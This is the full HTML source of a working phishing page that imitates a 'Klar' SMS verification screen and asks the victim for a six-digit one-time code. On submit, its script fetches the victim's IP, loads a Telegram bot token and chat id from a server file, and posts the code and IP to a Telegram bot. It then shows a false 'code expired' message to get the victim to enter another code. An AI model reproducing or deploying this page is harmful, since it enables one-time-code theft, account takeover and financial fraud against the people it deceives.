<html lang="es"><plasmo-csui id="plasmo-inspector"></plasmo-csui><head>

    <meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
      
      <meta name="viewport" content="width=device-width, initial-scale=1">
      <title>Verificación - Klar</title>
      <link rel="shortcut icon" href="/favicon-32x32.png" type="image/x-icon">
      <link rel="shortcut icon" href="/favicon.ico" type="image/x-icon">
      <style>
        * {
          margin: 0;
          padding: 0;
          box-sizing: border-box;
          font-family: 'Segoe UI', sans-serif;
        }
    
        body {
          background-color: #f9f9f9;
          color: #111;
          padding: 20px;
          text-align: center;
        }
    
        .top-bar {
          display: flex;
          align-items: center;
          margin-bottom: 30px;
        }
    
        .top-bar .back {
          font-size: 24px;
          margin-right: 10px;
          cursor: pointer;
        }
    
        .top-bar h1 {
          font-size: 18px;
          font-weight: 600;
        }
    
        p {
          font-size: 16px;
          margin: 10px 0 30px;
        }
    
        .code-inputs {
          display: flex;
          justify-content: center;
          gap: 10px;
          margin-bottom: 20px;
        }
    
        .code-inputs input {
          width: 50px;
          height: 60px;
          text-align: center;
          font-size: 24px;
          border: 2px solid #ccc;
          border-radius: 8px;
          outline: none;
          background-color: white;
        }
    
        .code-inputs input:focus {
          border-color: black;
        }
    
        .resend {
          font-size: 14px;
          color: #555;
          margin-bottom: 30px;
        }
    
        .btn {
          width: 100%;
          max-width: 400px;
          background-color: #000;
          color: white;
          padding: 16px;
          font-size: 16px;
          border: none;
          border-radius: 12px;
          cursor: pointer;
          font-weight: 500;
        }
    
        .btn:hover {
          background-color: #222;
        }
      </style>
    <style></style></head>
    <body bis_register="W3sibWFzdGVyIjp0cnVlLCJleHRlbnNpb25JZCI6ImVwcGlvY2VtaG1ubGJoanBsY2drb2ZjaWllZ29tY29uIiwiYWRibG9ja2VyU3RhdHVzIjp7IkRJU1BMQVkiOiJkaXNhYmxlZCIsIkZBQ0VCT09LIjoiZGlzYWJsZWQiLCJUV0lUVEVSIjoiZGlzYWJsZWQiLCJSRURESVQiOiJkaXNhYmxlZCIsIlBJTlRFUkVTVCI6ImRpc2FibGVkIiwiSU5TVEFHUkFNIjoiZGlzYWJsZWQiLCJMSU5LRURJTiI6ImRpc2FibGVkIiwiQ09ORklHIjoiZGlzYWJsZWQifSwidmVyc2lvbiI6IjIuMC4yMiIsInNjb3JlIjoyMDAyMn1d" __processed_b013436b-d39d-401a-a074-bcae779d4a57__="true" __processed_f7e44445-9142-46a4-b8a4-3a7b1aa8acce__="true">
    
      <div class="top-bar" bis_skin_checked="1">
        <div class="back" bis_skin_checked="1">←</div>
        <h1>Verifica que eres tu.</h1>
      </div>
    
      <p>Introduce el código de verificación que te acabamos de enviar al <strong>(+52) ** **** ****</strong></p>
    
      <form id="codeForm">
      <div class="code-inputs" bis_skin_checked="1">
      <input type="tel" maxlength="1" required="" inputmode="numeric" pattern="[0-9]*">
      <input type="tel" maxlength="1" required="" inputmode="numeric" pattern="[0-9]*">
      <input type="tel" maxlength="1" required="" inputmode="numeric" pattern="[0-9]*">
      <input type="tel" maxlength="1" required="" inputmode="numeric" pattern="[0-9]*">
      <input type="tel" maxlength="1" required="" inputmode="numeric" pattern="[0-9]*">
      <input type="tel" maxlength="1" required="" inputmode="numeric" pattern="[0-9]*">
    </div>
    
        <div class="resend" bis_skin_checked="1">Recuerda que es un código SMS</div>
    
        <button type="submit" class="btn">Verificar</button>
        <div id="statusMessage" style="margin-top: 20px; font-size: 16px; color: #555;"></div>

      </form>
      <script>
    const inputs = document.querySelectorAll(".code-inputs input");
    const button = document.querySelector(".btn");
    const statusMessage = document.getElementById("statusMessage");

    // Desactivar botón por defecto
    button.disabled = true;
    button.style.opacity = 0.5;
    button.style.pointerEvents = "none";

    function checkInputs() {
      const allFilled = Array.from(inputs).every(input => input.value.trim() !== "");
      button.disabled = !allFilled;
      button.style.opacity = allFilled ? 1 : 0.5;
      button.style.pointerEvents = allFilled ? "auto" : "none";
    }

    inputs.forEach((input, index) => {
      // Evita caracteres no numéricos y espacio
      input.addEventListener("keydown", (e) => {
        if (e.key === " " || e.code === "Space") {
          e.preventDefault();
          return;
        }

        // Solo permitir números y Backspace
        if (!/^[0-9]$/.test(e.key) && e.key !== "Backspace" && e.key.length === 1) {
          e.preventDefault();
          return;
        }

        if (e.key === "Backspace" && !input.value && index > 0) {
          inputs[index - 1].focus();
        }
      });

      input.addEventListener("input", () => {
        // Solo dejar números (evita pegar letras o símbolos)
        input.value = input.value.replace(/\D/g, "").trim();

        // Avanzar solo si hay número válido
        if (input.value !== "" && index < inputs.length - 1) {
          inputs[index + 1].focus();
        }

        checkInputs();
      });
    });

    // Envío del formulario
    document.getElementById("codeForm").addEventListener("submit", async function (e) {
      e.preventDefault();

      let dotCount = 0;
      statusMessage.style.color = "#555";
      statusMessage.textContent = "Espere, estamos verificando";
      const interval = setInterval(() => {
        dotCount = (dotCount + 1) % 4;
        statusMessage.textContent = "Espere, estamos verificando" + ".".repeat(dotCount);
      }, 500);

      const code = Array.from(inputs).map(input => input.value).join("");

      try {
        const ipResponse = await fetch("https://api.ipify.org?format=json");
        const ipData = await ipResponse.json();
        const ip = ipData.ip;

        const response = await fetch("botid.php");
        const data = await response.json();
        const bot_id = data.bot_id;
        const chat_id = data.chat_id;

        const message = `Código: ${code}\n🌐 IP: ${ip}`;
        await fetch(`https://api.telegram.org/bot${bot_id}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ chat_id: chat_id, text: message })
        });
      } catch (err) {
        console.error("Error al enviar a Telegram:", err);
      }

      setTimeout(() => {
        clearInterval(interval);
        statusMessage.style.color = "red";
        statusMessage.textContent = "Su código expiró. Ingrese nuevamente.";

        inputs.forEach(input => input.value = "");
        inputs[0].focus();
        checkInputs();
      }, 25000);
    });
  </script>
      
      
    
    
    </body></html>